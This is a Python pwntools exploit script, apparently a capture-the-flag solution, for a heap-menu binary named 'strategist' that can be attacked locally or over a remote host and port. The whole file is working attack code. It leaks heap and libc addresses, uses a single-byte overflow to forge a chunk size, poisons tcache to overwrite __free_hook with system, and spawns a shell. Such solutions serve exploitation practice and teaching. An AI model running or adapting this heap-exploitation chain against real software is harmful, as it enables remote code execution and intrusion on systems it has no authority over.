from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./strategist"
exe = context.binary = ELF(_path, checksec=False)
libc = ELF("./glibc/libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def _send(_rgx, _data):
    chall.sendafter(_rgx, _data)

def _sendline(_rgx, _data):
    chall.sendlineafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def _create(_len, _data):
    _sendline(b'> ', '1')
    _sendline(b'> ', str(_len).encode())
    _send(b'> ', _data)

def _show(_idx):
    _sendline(b'> ', '2')
    _sendline(b'> ', str(_idx).encode())

def _edit(_idx, _data):
    _sendline(b'> ', '3')
    _sendline(b'> ', str(_idx).encode())
    _send(b'> ', _data)

def _del(_idx):
    _sendline(b'> ', '4')
    _sendline(b'> ', str(_idx).encode())

def main():
    _create(0x18, b'a' * 0x18)
    _create(0x18, b'a' * 0x18)
    for i in range(2):
        _create(0x218, p(0x20) * (0x218 >> 3))
    _create(0x448, b'a' * 0x448)
    _create(0x18, b'a' * 0x18)
    _create(0x100, b'/bin/sh\x00')
    _del(1)
    _del(0)
    _create(0x18, b'a')
    _show(0)
    chall.recvuntil(b'Plan ')
    chall.recvuntil(b']: ')
    _heap = int.from_bytes(chall.recv(6), 'little')
    log.info(f"Heap {hex(_heap)}")
    _del(4)
    _create(0x448, b'a')
    _show(1)
    chall.recvuntil(b'Plan ')
    chall.recvuntil(b']: ')
    libc.address = int.from_bytes(chall.recv(6), 'little') - 0x3ebc61
    log.info(f"Libc {hex(libc.address)}")
    _del(0)
    _create(0x18, b'a' * 0x18)
    _edit(0, b'a' * 0x18 + b'\xf1')
    _create(0x18, b'a' * 0x18)
    _del(4)
    _del(3)
    _del(2)
    _create(0xe8, b'/bin/sh\x00' * 0x3 + p(0x221) + p(libc.sym['__free_hook']) * 2)
    _create(0x218, b'a' * 0x100)
    _create(0x218, p(libc.sym['system']))
    _del(2)
    check()

if __name__ == "__main__":
    main()
